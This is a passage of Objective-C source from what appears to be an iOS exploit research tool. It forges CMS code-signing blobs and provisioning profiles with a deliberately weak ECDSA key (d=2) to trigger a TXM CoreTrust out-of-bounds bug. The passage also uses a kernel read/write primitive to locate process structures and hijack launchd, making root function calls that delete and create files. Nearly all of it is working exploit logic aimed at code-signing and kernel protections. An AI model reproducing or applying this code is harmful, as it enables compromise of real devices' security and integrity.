    static const uint8_t kOidMD[]        = { 0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x09, 0x04 };

    uint8_t ecDigest[64] = {0};
    size_t ecDlen = 0;
    if (!KPXT4ComputeDigestForHashKind(3, eContentData, ecDigest, &ecDlen) || ecDlen != 32) return nil;

    NSData *oidDataTLV = KPDerMakeTLV(0x06, kOidData, sizeof(kOidData));
    NSMutableData *ctBody = [NSMutableData dataWithData:KPDerMakeTLV(0x06, kOidCT, sizeof(kOidCT))];
    [ctBody appendData:KPDerMakeTLV(0x31, (const uint8_t *)oidDataTLV.bytes, oidDataTLV.length)];
    NSData *ctAttr = KPDerMakeTLV(0x30, (const uint8_t *)ctBody.bytes, ctBody.length);

    NSData *mdOct = KPDerMakeTLV(0x04, ecDigest, 32);
    NSMutableData *mdBody = [NSMutableData dataWithData:KPDerMakeTLV(0x06, kOidMD, sizeof(kOidMD))];
    [mdBody appendData:KPDerMakeTLV(0x31, (const uint8_t *)mdOct.bytes, mdOct.length)];
    NSData *mdAttr = KPDerMakeTLV(0x30, (const uint8_t *)mdBody.bytes, mdBody.length);

    NSMutableData *attrsBody = [NSMutableData dataWithData:ctAttr];
    [attrsBody appendData:mdAttr];
    NSData *signedAttrsTLV = KPDerMakeTLV(0xa0, (const uint8_t *)attrsBody.bytes, attrsBody.length);
    NSData *signedAttrsSet = KPDerMakeTLV(0x31, (const uint8_t *)attrsBody.bytes, attrsBody.length);

    uint8_t saDigest[64] = {0};
    size_t saDlen = 0;
    if (!KPXT4ComputeDigestForHashKind(3, signedAttrsSet, saDigest, &saDlen) || saDlen != 32) return nil;
    uint8_t zmod[32] = {0};
    KPXT4DigestModQ(saDigest, 32, kXT4Q256, sizeof(kXT4Q256), zmod);

    uint8_t r32[32] = {0}, s32[32] = {0};
    int ok = 0;
    if (sigMode == 10) {
        uint8_t dTwo[32] = {0};
        dTwo[31] = 2;
        ok = kp256_kptx_p256_ecdsa_sign(zmod, dTwo, r32, s32);
    } else {
        int u2m = (sigMode == 11) ? 1 : ((sigMode == 12) ? 2 : 4);
        ok = kp256_kptx_p256_ecdsa_small_u2_sign(zmod, u2m, r32, s32);
    }
    if (!ok) return nil;

    NSData *intR = KPXT4DerMakeBigInt(r32, 32);
    NSData *intS = KPXT4DerMakeBigInt(s32, 32);
    if (!intR || !intS) return nil;
    NSMutableData *rsBody = [NSMutableData dataWithData:intR];
    [rsBody appendData:intS];
    NSData *sigSeq = KPDerMakeTLV(0x30, (const uint8_t *)rsBody.bytes, rsBody.length);
    NSData *sigOctet = KPDerMakeTLV(0x04, (const uint8_t *)sigSeq.bytes, sigSeq.length);

    NSData *digOidTLV = KPDerMakeTLV(0x06, kOidSha256, sizeof(kOidSha256));
    NSData *digAlg = KPDerMakeTLV(0x30, (const uint8_t *)digOidTLV.bytes, digOidTLV.length);
    NSData *sigOidTLV = KPDerMakeTLV(0x06, kOidEcSha256, sizeof(kOidEcSha256));
    NSData *sigAlg = KPDerMakeTLV(0x30, (const uint8_t *)sigOidTLV.bytes, sigOidTLV.length);

    NSMutableData *sidBody = [NSMutableData dataWithData:scd[@"issuer"]];
    [sidBody appendData:scd[@"serial"]];
    NSData *sid = KPDerMakeTLV(0x30, (const uint8_t *)sidBody.bytes, sidBody.length);

    uint8_t verOne = 1;
    NSData *verTLV = KPDerMakeTLV(0x02, &verOne, 1);

    NSMutableData *siBody = [NSMutableData dataWithData:verTLV];
    [siBody appendData:sid];
    [siBody appendData:digAlg];
    [siBody appendData:signedAttrsTLV];
    [siBody appendData:sigAlg];
    [siBody appendData:sigOctet];
    NSData *si = KPDerMakeTLV(0x30, (const uint8_t *)siBody.bytes, siBody.length);

    NSData *ecOctet = KPDerMakeTLV(0x04, (const uint8_t *)eContentData.bytes, eContentData.length);
    NSData *ecA0 = KPDerMakeTLV(0xa0, (const uint8_t *)ecOctet.bytes, ecOctet.length);
    NSMutableData *eciBody = [NSMutableData dataWithData:oidDataTLV];
    [eciBody appendData:ecA0];
    NSData *eci = KPDerMakeTLV(0x30, (const uint8_t *)eciBody.bytes, eciBody.length);

    NSMutableData *certsBody = [NSMutableData dataWithData:signerCertDER];
    for (NSData *mc in middleCerts) [certsBody appendData:mc];
    NSData *certsA0 = KPDerMakeTLV(0xa0, (const uint8_t *)certsBody.bytes, certsBody.length);

    NSMutableData *sdBody = [NSMutableData dataWithData:verTLV];
    [sdBody appendData:KPDerMakeTLV(0x31, (const uint8_t *)digAlg.bytes, digAlg.length)];
    [sdBody appendData:eci];
    [sdBody appendData:certsA0];
    [sdBody appendData:KPDerMakeTLV(0x31, (const uint8_t *)si.bytes, si.length)];
    NSData *sd = KPDerMakeTLV(0x30, (const uint8_t *)sdBody.bytes, sdBody.length);

    NSMutableData *ciBody = [NSMutableData dataWithData:KPDerMakeTLV(0x06, kOidSD, sizeof(kOidSD))];
    [ciBody appendData:KPDerMakeTLV(0xa0, (const uint8_t *)sd.bytes, sd.length)];
    return KPDerMakeTLV(0x30, (const uint8_t *)ciBody.bytes, ciBody.length);
}

@implementation KPTXMWindowBugModule

- (instancetype)init {
    self = [super init];
    if (self) {
        _identifier = @"root.txm.window_l4_oob";
        _title = @"TXM ECDSA L<4 d=2 v7.22";
        _subtitle = @"24A446 TXM CoreTrust L<4 bit-reader triggers via srcMacho cs_blob + fresh-UUID prof (d=2, BasicConstraints+KeyUsage).";
        _icon = @"exclamationmark.shield.fill";
        _section = KPTestSectionRoot;
        _excludedFromRunAll = YES;
        _lastRunPassed = NO;
        _statusSummary = @"Not run (v7.22 d=2 srcMacho cs_blob + fresh-UUID prof)";
    }
    return self;
}

- (NSString *)runReport {
    self.lastRunPassed = NO;
    self.statusSummary = @"Running v7.22";
    NSMutableString *report = [NSMutableString string];
    [report setString:[NSString stringWithFormat:@"=== KexProofV6 TXM Bit-Reader L<4 Probe v7.22 marker=%s ===\n", "txmd2-v1"]];

    NSString *docsDir = KPXT4DocumentsDir();
    NSString *stagePath = [docsDir stringByAppendingPathComponent:@"txm_bug_stage.txt"];
    NSString *tracePath = KPXT4TracePath();
    NSString *bootPath = [docsDir stringByAppendingPathComponent:@"txm_boottime.bin"];

    struct timeval btNow = {0};
    size_t btLen = sizeof(btNow);
    sysctlbyname("kern.boottime", &btNow, &btLen, NULL, 0);

    NSData *prevStage = [NSData dataWithContentsOfFile:stagePath];
    NSString *prevStageStr = prevStage ? ([[NSString alloc] initWithData:prevStage encoding:NSUTF8StringEncoding] ?: @"") : @"";
    prevStageStr = [prevStageStr stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceAndNewlineCharacterSet];
    NSData *prevBtData = [NSData dataWithContentsOfFile:bootPath];
    BOOL bootChanged = NO;
    if (prevBtData.length == sizeof(struct timeval)) {
        struct timeval prevBt = {0};
        memcpy(&prevBt, prevBtData.bytes, sizeof(prevBt));
        bootChanged = (prevBt.tv_sec != btNow.tv_sec) || (prevBt.tv_usec != btNow.tv_usec);
    }
    KPXT4WriteSmallSync(bootPath, [NSData dataWithBytes:&btNow length:sizeof(btNow)]);

    NSString *prevTrace = [NSString stringWithContentsOfFile:tracePath encoding:NSUTF8StringEncoding error:nil];
    if (prevTrace.length) {
        NSString *prevSave = [docsDir stringByAppendingPathComponent:@"txm_bug_trace_prev.log"];
        [[NSFileManager defaultManager] removeItemAtPath:prevSave error:nil];
        [[NSFileManager defaultManager] moveItemAtPath:tracePath toPath:prevSave error:nil];
    }
    KPXT4WriteTraceSync(report);
    KPXT4FsyncDir(docsDir);

    KPXT4Out(report, @"Device build=%@ machine=%@ pid=%d bootChanged=%d prevStage=%@",
             KPXT4SysctlStr("kern.osversion"), KPXT4SysctlStr("hw.machine"), getpid(), bootChanged,
             prevStageStr.length ? prevStageStr : @"(none)");
    if (prevTrace.length) {
        NSArray<NSString *> *lines = [prevTrace componentsSeparatedByString:@"\n"];
        NSUInteger start = lines.count > 45 ? lines.count - 45 : 0;
        NSMutableArray<NSString *> *tail = [NSMutableArray array];
        for (NSUInteger i = start; i < lines.count; i++) {
            if (lines[i].length) [tail addObject:lines[i]];
        }
        KPXT4Out(report, @"=== PREV TRACE TAIL ===\n%@", [tail componentsJoinedByString:@"\n"]);
    }

    NSString *bundlePath = NSBundle.mainBundle.bundlePath;
    NSString *provPath = [bundlePath stringByAppendingPathComponent:@"embedded.mobileprovision"];
    NSData *origCMS = [NSData dataWithContentsOfFile:provPath];
    NSString *srcExecPath = NSBundle.mainBundle.executablePath;
    NSData *infoData = [NSData dataWithContentsOfFile:[bundlePath stringByAppendingPathComponent:@"Info.plist"]];
    NSData *srcMacho = [NSData dataWithContentsOfFile:srcExecPath];
    NSString *execName = srcExecPath.lastPathComponent ?: @"KexProofV6";

    NSMutableArray<NSData *> *profG = nil;
    NSData *profEContent = nil;
    BOOL profOK = origCMS.length ? KPXTExtractGenuineCertsAndUUID(origCMS, &profG, nil, &profEContent) : NO;
    uint32_t csDataOff = 0, csDataSize = 0, csLcOff = 0;
    BOOL locOK = KPXT6LocateMachoCS(srcMacho, &csDataOff, &csDataSize, &csLcOff);
    NSData *origSB = locOK ? [srcMacho subdataWithRange:NSMakeRange(csDataOff, csDataSize)] : nil;
    NSArray<NSNumber *> *sbTypes = nil;
    NSArray<NSData *> *sbBlobs = nil;
    BOOL sbOK = origSB ? KPXT6ParseSuperblob(origSB, &sbTypes, &sbBlobs) : NO;
    NSData *origCSBlobCMS = nil;
    NSData *origCDBlob = nil;
    NSData *origCSBlobWrapper = nil;
    NSMutableString *sbSummary = [NSMutableString string];
    if (sbOK) {
        for (NSUInteger i = 0; i < sbTypes.count; i++) {
            uint32_t t = [sbTypes[i] unsignedIntValue];
            NSData *bl = sbBlobs[i];
            const uint8_t *bp = (const uint8_t *)bl.bytes;
            uint32_t m = bl.length >= 4 ? KPXT6BE32(bp) : 0;
            [sbSummary appendFormat:@"t=0x%x:l=%lu ", t, (unsigned long)bl.length];
            if (t == 0x10000 && bl.length > 8 && m == 0xfade0b01) {
                origCSBlobCMS = [bl subdataWithRange:NSMakeRange(8, bl.length - 8)];
                origCSBlobWrapper = bl;
            }
            if (t == 0) origCDBlob = bl;
        }
    }
    KPXT4Out(report, @"Sources: machoLen=%lu provLen=%lu profOK=%d csBlob locOK=%d dataSize=%u sbOK=%d csCMSLen=%lu CDLen=%lu wrapLen=%lu",
             (unsigned long)srcMacho.length, (unsigned long)origCMS.length, profOK, locOK, csDataSize, sbOK,
             (unsigned long)origCSBlobCMS.length, (unsigned long)origCDBlob.length, (unsigned long)origCSBlobWrapper.length);
    if (!profOK || !srcMacho.length || !infoData.length || !sbOK || !origCSBlobCMS.length || !origCDBlob.length) {
        KPXT4Out(report, @"VERDICT: V70_SRC_OR_CSBLOB_INVALID");
        self.statusSummary = @"src/csblob invalid";
        return report;
    }
    KPXT4Out(report, @"slots: %@", sbSummary);

    NSMutableArray<NSData *> *origCSG = nil;
    KPXTExtractGenuineCertsAndUUID(origCSBlobCMS, &origCSG, nil, nil);
    NSData *origSignerCert = origCSG.firstObject ?: KPXTBlob(kXT_CERT_D2_S, sizeof(kXT_CERT_D2_S));
    NSInteger origSidTag = 0;
    NSInteger origSIdx = -1;
    if (origCSG.count) {
        origSIdx = KPXT4FindSignerIndex(origCSBlobCMS, origCSG, &origSidTag, nil);
        if (origSIdx >= 0 && origSIdx < (NSInteger)origCSG.count) origSignerCert = origCSG[(NSUInteger)origSIdx];
    }
    NSDictionary *origSignerInfo = KPXT4ExtractCertDict(origSignerCert);
    NSData *origSigAlgOID = origSignerInfo[@"sigAlgOID"];
    NSString *origSigOIDHex = origSigAlgOID.length ? KPXT4HexShort((const uint8_t *)origSigAlgOID.bytes, origSigAlgOID.length) : @"?";
    KPXT4Out(report, @"orig signer cert idx=%ld sidTag=0x%lx origCSG.count=%lu sigAlgOID=%@ ck=%d hk=%d",
             (long)origSIdx, (long)origSidTag, (unsigned long)origCSG.count,
             origSigOIDHex, [origSignerInfo[@"ck"] intValue], [origSignerInfo[@"hk"] intValue]);

    NSData *sbOrigControl = KPXT6ReplaceSlotInPlace(origSB, 0x10000, origCSBlobWrapper, NULL, NULL);
    KPXT4Out(report, @"In-place control byte-identical origSB: %d", sbOrigControl && [sbOrigControl isEqualToData:origSB]);
    NSMutableArray<NSString *> *allAmfiLines = [NSMutableArray array];
    int amfiDoprntFlag = -1;
    KPXT6CRing lastAfterRing = {0};
    BOOL haveLastAfterRing = NO;

    // KRW bulk + clean launchd worker session
    int quiesceSt = krw_transport_quiesce(10000);
    BOOL bulkActive = KPS3BeginBulkSession(report);
    KPXT4Out(report, @"KRW bulk session begin: quiesce=%d bulkActive=%d (marker=%s)", quiesceSt, bulkActive, "txm6-v18");
    @try {
        if (!bulkActive) {
            KPXT4Out(report, @"VERDICT: V70_BULK_KRW_BEGIN_FAIL");
            self.statusSummary = @"Bulk KRW begin fail";
            return report;
        }
        KRWInfo info = krw_info();
        uint64_t slide = info.kernelSlide;
        uint64_t roStart = 0, roEnd = 0;
        KPRead64(KP24A446ROZoneBoundsUnslid + slide, &roStart);
        KPRead64(KP24A446ROZoneBoundsUnslid + 8 + slide, &roEnd);
        KPRSetROZoneBounds(roStart, roEnd);

        uint64_t selfProc = 0, launchdProc = 0, selfTask = 0, launchdTask = 0;
        BOOL procPreflightOK = NO;
        uint32_t lPid = 0;
        for (int attempt = 0; attempt < 3 && !procPreflightOK; attempt++) {
            selfProc = KPFindSelfProc24A446(slide, report);
            selfTask = selfProc ? (selfProc + KP24A446ProcTaskOffset) : 0;
            uint64_t procRO = selfProc ? KPRReadKObjPtr(selfProc + KP24A446ProcROOffset) : 0;
            uint64_t prTask = procRO ? KPRReadKObjPtr(procRO + KP24A446ProcROTaskOffset) : 0;
            launchdProc = KPS3FindProcByPid24A446(1, slide, report);
            launchdTask = launchdProc ? (launchdProc + KP24A446ProcTaskOffset) : 0;
            lPid = 0;
            if (launchdProc) KPRead32(launchdProc + KP24A446ProcPidOffset, &lPid);
            uint64_t lProcRO = launchdProc ? KPRReadKObjPtr(launchdProc + KP24A446ProcROOffset) : 0;
            BOOL lOk = (lProcRO && KPRReadKObjPtr(lProcRO + KP24A446ProcROTaskOffset) == launchdTask);
            procPreflightOK = (launchdProc && lPid == 1 && lOk && selfTask && prTask == selfTask);
            if (!procPreflightOK) usleep(300000);
        }
        KPXT4Out(report, @"proc preflight ok=%d lPid=%u", procPreflightOK, lPid);
        if (!procPreflightOK) {
            KPXT4Out(report, @"VERDICT: V70_PREFLIGHT_PROC_LAYOUT_FAIL");
            return report;
        }

        uint64_t localScrSlide = KPRLocalSharedCacheSlide();
        uint32_t selfScr = 0, lScr = 0;
        BOOL haveSelfScr = KPRRead32(selfTask + 0x644, &selfScr);
        BOOL haveLScr = KPRRead32(launchdTask + 0x644, &lScr);
        BOOL fnOk = (haveSelfScr && haveLScr &&
                     (selfScr & 0xfffU) == 0 && (lScr & 0xfffU) == 0 &&
                     selfScr != 0xffffffffU && lScr != 0xffffffffU &&
                     selfScr == (uint32_t)localScrSlide);
        int64_t fnAdjust = fnOk ? ((int64_t)lScr - (int64_t)selfScr) : 0;
        if (fnOk && ((uint64_t)fnAdjust & 0xfffULL) != 0) fnOk = NO;
        KPXT4Out(report, @"fnAdjust: local=0x%llx selfScr=0x%x lScr=0x%x adjust=%lld fnOk=%d",
                 (unsigned long long)localScrSlide, selfScr, lScr, (long long)fnAdjust, fnOk);
        if (!fnOk) {
            KPXT4Out(report, @"VERDICT: V70_FNADJUST_UNVERIFIED_SAFE_STOP");
            self.statusSummary = @"fnAdjust unverified (safe stop)";
            return report;
        }

        KPRSession ls;
        memset(&ls, 0, sizeof(ls));
        BOOL lsStarted = NO;
        uint64_t lbuf = 0;
        int64_t ldFnAdjust = fnAdjust;
        NSMutableString *srep = [[NSMutableString alloc] init];

        @try {
            NSString *ldVerdict = nil, *ldSummary = nil;
            if (!KPRLaunchdSessionStart(&ls, launchdTask, slide, selfTask, srep, "txm77-ld", &ldVerdict, &ldSummary)) {
                lsStarted = ls.active;
                KPXT6FlushBuf(srep);
                KPXT4Out(report, @"launchd classic session start failed: %@ %@ (clean)", ldVerdict, ldSummary);
                KPXT4Out(report, @"VERDICT: V70_LAUNCHD_SESSION_FAIL");
                return report;
            }
            lsStarted = YES;
            KPXT6FlushBuf(srep);
            KPXT4Out(report, @"launchd classic KPRSession started thread=0x%llx", (unsigned long long)ls.thread);

            uint64_t getpidFn = KPRTargetFn(KPRFnAddr("getpid"), fnAdjust);
            uint64_t getuidFn = KPRTargetFn(KPRFnAddr("getuid"), fnAdjust);
            uint64_t geteuidFn = KPRTargetFn(KPRFnAddr("geteuid"), fnAdjust);
            uint64_t rPidRaw = 0, rUidRaw = 0, rEuidRaw = 0;
            KPXT4SetDurableStage(@"v70_rc_getpid");
            BOOL pidCall = KPRSessionCall(&ls, getpidFn, NULL, 0, NULL, 0, 6000, &rPidRaw, srep, "v67.getpid");
            KPXT6FlushBuf(srep);
            int32_t rPid = KPRRetInt32(rPidRaw);
            BOOL rootIdsOK = NO;
            if (pidCall && rPid == 1 && ls.havePending) {
                BOOL uidCall = KPRSessionCall(&ls, getuidFn, NULL, 0, NULL, 0, 6000, &rUidRaw, srep, "v67.getuid");
                BOOL euidCall = uidCall && KPRSessionCall(&ls, geteuidFn, NULL, 0, NULL, 0, 6000, &rEuidRaw, srep, "v67.geteuid");
                KPXT6FlushBuf(srep);
                rootIdsOK = (uidCall && euidCall && KPRRetInt32(rUidRaw) == 0 && KPRRetInt32(rEuidRaw) == 0 && ls.havePending);
            } else {
                KPXT6FlushBuf(srep);
            }
            KPXT4Out(report, @"ld ids gate: getpid=%d rootIdsOK=%d pending=%d", rPid, rootIdsOK, ls.havePending);
            if (!rootIdsOK) {
                KPXT4Out(report, @"VERDICT: V70_ROOTIDS_GATE_FAIL_CLEAN");
                return report;
            }

            uint64_t mallocFn = KPRTargetFn(KPRFnAddr("malloc"), fnAdjust);
            uint64_t ma[1] = { 0x100000 };
            uint64_t lbufRaw = 0;
            BOOL mallocOK = KPRSessionCall(&ls, mallocFn, ma, 1, NULL, 0, 6000, &lbufRaw, srep, "txm70.malloc");
            KPXT6FlushBuf(srep);
            KPXT4Out(report, @"launchd malloc(1MB): ok=%d raw=0x%llx pending=%d", mallocOK, (unsigned long long)lbufRaw, ls.havePending);
            if (!mallocOK || !KPRIsPlausibleUserPtr(lbufRaw)) {
                KPXT4Out(report, @"VERDICT: V70_MALLOC_FAIL_CLEAN");
                return report;
            }
            lbuf = lbufRaw;
            uint64_t setjmpFn = KPRTargetFn(KPRFnAddr("setjmp"), fnAdjust);
            if (!setjmpFn) setjmpFn = KPRTargetFn(KPRFnAddr("_setjmp"), fnAdjust);
            if (!setjmpFn) {
                KPXT4Out(report, @"setjmp fn resolve failed");
                return report;
            }

            uint64_t childArgAddr = lbuf + 0x9000;
            KPRPlantString(&ls, setjmpFn, childArgAddr, "--child-probe", srep, "txm70.childarg");
            uint64_t helperArgAddr = lbuf + 0x9200;
            KPRPlantString(&ls, setjmpFn, helperArgAddr, "--kphelper", srep, "txm70.helperarg");
            KPXT6FlushBuf(srep);

            KPXTLd ldCtx;
            memset(&ldCtx, 0, sizeof(ldCtx));
            ldCtx.s = &ls;
            ldCtx.fnAdjust = fnAdjust;
            ldCtx.bufBase = lbuf + 0x20000;
            ldCtx.setjmpFn = setjmpFn;
            ldCtx.openFn = KPXT_LdFn(&ldCtx, "open");
            ldCtx.closeFn = KPXT_LdFn(&ldCtx, "close");
            ldCtx.readFn = KPXT_LdFn(&ldCtx, "read");
            ldCtx.writeFn = KPXT_LdFn(&ldCtx, "write");
            ldCtx.mkdirFn = KPXT_LdFn(&ldCtx, "mkdir");
            ldCtx.chmodFn = KPXT_LdFn(&ldCtx, "chmod");
            ldCtx.killFn = KPXT_LdFn(&ldCtx, "kill");
            ldCtx.accessFn = KPXT_LdFn(&ldCtx, "access");

            // Direct KRW console_ring baseline (AMFI _doprnt target) + legacy msgbuf info
            KPXT4SetDurableStage(@"v72_cring_baseline");
            KPXT6CRing baseCR = {0};
            BOOL baseCROK = KPXT6CRingRead(&baseCR, slide);
            uint32_t flagWord = 0;
            if (KPRRead32(0xfffffff007d92710ULL + slide, &flagWord)) amfiDoprntFlag = (int)((flagWord >> 16) & 0xffU);
            NSString *baseSample = nil;
            if (baseCROK && baseCR.size > 256) {
                uint32_t stIdx = (baseCR.wOff + baseCR.size - 256U) % baseCR.size;
                baseSample = KPXT6KMsgCleanText(KPXT6KMsgReadSlice(baseCR.dataP, baseCR.size, stIdx, 256));
            }
            NSString *baseSampleShort = baseSample.length > 260 ? [baseSample substringFromIndex:baseSample.length - 260] : baseSample;
            baseSampleShort = [baseSampleShort stringByReplacingOccurrencesOfString:@"\n" withString:@" | "];
            KPXT6KMsgRing baseMsg = {0};
            BOOL baseMsgOK = KPXT6KMsgReadInfo(&baseMsg, slide);
            KPXT4Out(report, @"CRING baseline ok=%d dataP=0x%llx size=%u wOff=%u avail=%u doprntFlagByte=%d | msgbuf ok=%d size=%u sample=%@",
                     baseCROK, (unsigned long long)baseCR.dataP, baseCR.size, baseCR.wOff, baseCR.avail, amfiDoprntFlag,
                     baseMsgOK, baseMsg.size, baseSampleShort.length ? baseSampleShort : @"<none>");


            uint64_t freeB0 = [[NSFileManager.defaultManager attributesOfFileSystemForPath:docsDir error:nil][NSFileSystemFreeSize] unsignedLongLongValue];
            NSMutableString *clRep = [[NSMutableString alloc] init];
            uint64_t rmdirFn = KPXT_LdFn(&ldCtx, "rmdir");
            for (NSString *oldRootName in @[@"txm16_runs", @"txm14_runs", @"txm13_runs", @"txm12_runs", @"txm11_runs", @"txm10_runs", @"txm9_runs"]) {
                NSString *oldRoot = [bundlePath stringByAppendingPathComponent:oldRootName];
                for (int oi = 0; oi < 24 && ls.havePending; oi++) {
                    NSString *od = [oldRoot stringByAppendingPathComponent:[NSString stringWithFormat:@"E%d.app", oi]];
                    KPXT4_LdUnlink(&ldCtx, [od stringByAppendingPathComponent:execName], clRep);
                    KPXT4_LdUnlink(&ldCtx, [od stringByAppendingPathComponent:@"embedded.mobileprovision"], clRep);
                    KPXT4_LdUnlink(&ldCtx, [od stringByAppendingPathComponent:@"Info.plist"], clRep);
                    if (rmdirFn && ls.havePending) {
                        uint64_t rpA = ldCtx.bufBase + 0x10000;
                        if (KPRPlantString(&ls, setjmpFn, rpA, od.UTF8String, clRep, "txm70.rmdir_p")) {
                            uint64_t ra[1] = { rpA };
                            uint64_t rr = 0;
                            KPRSessionCall(&ls, rmdirFn, ra, 1, NULL, 0, 5000, &rr, clRep, "txm70.rmdir");
                        }
                    }
                }
                if (rmdirFn && ls.havePending) {
                    uint64_t rpA = ldCtx.bufBase + 0x10000;
                    if (KPRPlantString(&ls, setjmpFn, rpA, oldRoot.UTF8String, clRep, "txm70.rmdir_p")) {
                        uint64_t ra[1] = { rpA };
                        uint64_t rr = 0;
                        KPRSessionCall(&ls, rmdirFn, ra, 1, NULL, 0, 5000, &rr, clRep, "txm70.rmdir");
                    }
                }
            }
            KPXT6FlushBuf(clRep);
            uint64_t freeB1 = [[NSFileManager.defaultManager attributesOfFileSystemForPath:docsDir error:nil][NSFileSystemFreeSize] unsignedLongLongValue];
            KPXT4Out(report, @"disk free before=%llu afterClean=%llu delta=%lld",
                     (unsigned long long)freeB0, (unsigned long long)freeB1, (long long)(freeB1 - freeB0));

            NSString *workRoot = [bundlePath stringByAppendingPathComponent:@"txm17_runs"];
            NSMutableString *ioRep = [[NSMutableString alloc] init];
            BOOL mkRoot = KPXT_LdMkdirChmod(&ldCtx, workRoot, 0755, ioRep);
            KPXT4Out(report, @"workRoot %@ mkdir=%d", workRoot, mkRoot);
            KPXT6FlushBuf(ioRep);

            (void)kXT_CERT_C0; (void)kXT_CERT_M_TRIG; (void)kXT_CERT_M_SAFE;
            (void)kXT_CERT_I; (void)kXT_CERT_S_TRIG; (void)kXT_CERT_S_SAFE;
            (void)kXT_PointQG; (void)kKPP17SigValid; (void)kKPP17SigL1; (void)kKPP17SigL2;
            (void)profG;

            NSData *d2S     = KPXTBlob(kXT_CERT_D2_S, sizeof(kXT_CERT_D2_S));
            NSData *d2C0    = KPXTBlob(kXT_CERT_D2_C0, sizeof(kXT_CERT_D2_C0));
            NSData *d2MSafe = KPXTBlob(kXT_CERT_D2_M_SAFE, sizeof(kXT_CERT_D2_M_SAFE));
            NSData *d2ML1   = KPXTBlob(kXT_CERT_D2_M_L1, sizeof(kXT_CERT_D2_M_L1));
            NSData *d2ML2   = KPXTBlob(kXT_CERT_D2_M_L2, sizeof(kXT_CERT_D2_M_L2));
            NSData *d2ML3   = KPXTBlob(kXT_CERT_D2_M_L3, sizeof(kXT_CERT_D2_M_L3));
            NSData *d2I     = KPXTBlob(kXT_CERT_D2_I, sizeof(kXT_CERT_D2_I));

            NSMutableArray<NSDictionary *> *cRuns = [NSMutableArray array];
            [cRuns addObject:@{@"label": @"ctrl-orig-src", @"kind": @"CTRL", @"trigger": @NO, @"execData": srcMacho, @"prov": origCMS, @"launchType": @0, @"p17uuid": @"origCMS-cached"}];

            NSArray<NSDictionary *> *baseSpecs = @[
                @{@"tag": @"s-d2-safe",  @"chain": @NO,  @"sig": @10, @"trig": @NO},
                @{@"tag": @"s-d2-L1",    @"chain": @NO,  @"sig": @11, @"trig": @YES},
                @{@"tag": @"s-d2-L2",    @"chain": @NO,  @"sig": @12, @"trig": @YES},
                @{@"tag": @"s-d2-L3",    @"chain": @NO,  @"sig": @13, @"trig": @YES},
                @{@"tag": @"ch-d2-safe", @"chain": @YES, @"sig": @10, @"trig": @NO,  @"mid": d2MSafe},
                @{@"tag": @"ch-d2-L1",   @"chain": @YES, @"sig": @10, @"trig": @YES, @"mid": d2ML1},
                @{@"tag": @"ch-d2-L2",   @"chain": @YES, @"sig": @10, @"trig": @YES, @"mid": d2ML2},
                @{@"tag": @"ch-d2-L3",   @"chain": @YES, @"sig": @10, @"trig": @YES, @"mid": d2ML3},
            ];
            for (NSDictionary *sp in baseSpecs) {
                NSString *lbl = [NSString stringWithFormat:@"cs-%@", sp[@"tag"]];
                BOOL isChain = [sp[@"chain"] boolValue];
                BOOL isTrig = [sp[@"trig"] boolValue];
                int sigMode = [sp[@"sig"] intValue];
                NSData *leaf = isChain ? d2C0 : d2S;
                NSArray<NSData *> *mids = isChain ? @[sp[@"mid"], d2I] : nil;
                NSData *cms = KPXT6BuildECSignerCMSMode(origCSBlobCMS, leaf, mids, NO, 0, origCDBlob,
                                                        isTrig, sigMode, NO, NO);
                NSString *cerr = cms ? KPXT6SelfCheckECMS(cms, leaf, 1 + mids.count, nil) : @"build nil";
                NSUInteger wrapLen = 0;
                NSData *m = (!cerr) ? KPXT6MachoWithCSBlob(srcMacho, origSB, csDataOff, csDataSize, cms, &wrapLen) : nil;
                KPXT4Out(report, @"[D2-CS-BUILD] label=%@ cmsLen=%lu wrapLen=%lu err=%@ built=%d",
                         lbl, (unsigned long)cms.length, (unsigned long)wrapLen, cerr ?: @"OK", m != nil);
                if (m) {
                    [cRuns addObject:@{@"label": lbl, @"kind": @"CSD2", @"trigger": @(isTrig),
                                       @"execData": m, @"prov": origCMS, @"launchType": @0, @"p17uuid": @"origCMS-cached"}];
                }
            }

            if (profEContent.length) {
                for (NSDictionary *sp in baseSpecs) {
                    NSString *lbl = [NSString stringWithFormat:@"prof-%@", sp[@"tag"]];
                    BOOL isChain = [sp[@"chain"] boolValue];
                    BOOL isTrig = [sp[@"trig"] boolValue];
                    int sigMode = [sp[@"sig"] intValue];
                    NSString *uStr = nil;
                    NSData *ecFresh = KPXTProf17FreshUUIDEContent(profEContent, &uStr);
                    NSData *leaf = isChain ? d2C0 : d2S;
                    NSArray<NSData *> *mids = isChain ? @[sp[@"mid"], d2I] : nil;
                    NSData *pcms = ecFresh ? KPXT6BuildProfD2CMS(ecFresh, leaf, mids, sigMode) : nil;
                    NSString *perr = pcms ? KPXT6SelfCheckECMS(pcms, leaf, 1 + mids.count, nil) : @"build nil";
                    KPXT4Out(report, @"[D2-PROF-BUILD] label=%@ cmsLen=%lu ecLen=%lu uuid=%@ err=%@",
                             lbl, (unsigned long)pcms.length, (unsigned long)ecFresh.length, uStr ?: @"(nil)", perr ?: @"OK");
                    if (pcms && !perr && uStr.length) {
                        [cRuns addObject:@{@"label": lbl, @"kind": @"PROFD2", @"trigger": @(isTrig),
                                           @"execData": srcMacho, @"prov": pcms, @"launchType": @0, @"p17uuid": uStr}];
                    }
                }
                NSString *uTpl = nil;
                NSData *ecTpl = KPXTProf17FreshUUIDEContent(profEContent, &uTpl);
                NSData *cmsTpl = ecTpl ? KPXTProf17MakeCMS(ecTpl, kKPP17SigL3, sizeof(kKPP17SigL3)) : nil;
                KPXT4Out(report, @"[P17-BUILD] label=p17-tpl-L3 cmsLen=%lu uuid=%@", (unsigned long)cmsTpl.length, uTpl ?: @"(nil)");
                if (cmsTpl.length && uTpl.length) {
                    [cRuns addObject:@{@"label": @"p17-tpl-L3", @"kind": @"P17EC", @"trigger": @YES,
                                       @"execData": srcMacho, @"prov": cmsTpl, @"launchType": @0, @"p17uuid": uTpl}];
                }
            }
            KPXT4Out(report, @"TXMD2 built runs count=%lu (all on srcMacho, len=%lu)", (unsigned long)cRuns.count, (unsigned long)srcMacho.length);
            if (cRuns.count == 0) {
                KPXT4Out(report, @"VERDICT: V722_NO_RUNS_BUILT");
                self.statusSummary = @"v722 no runs built";
                return report;
            }

            int bestLT = 0;
            BOOL bestLTFixed = NO;
            NSString *carrierInfo = [NSMutableString stringWithString:@"V722_SRCMACHO_D2_CS_PLUS_PROF"];
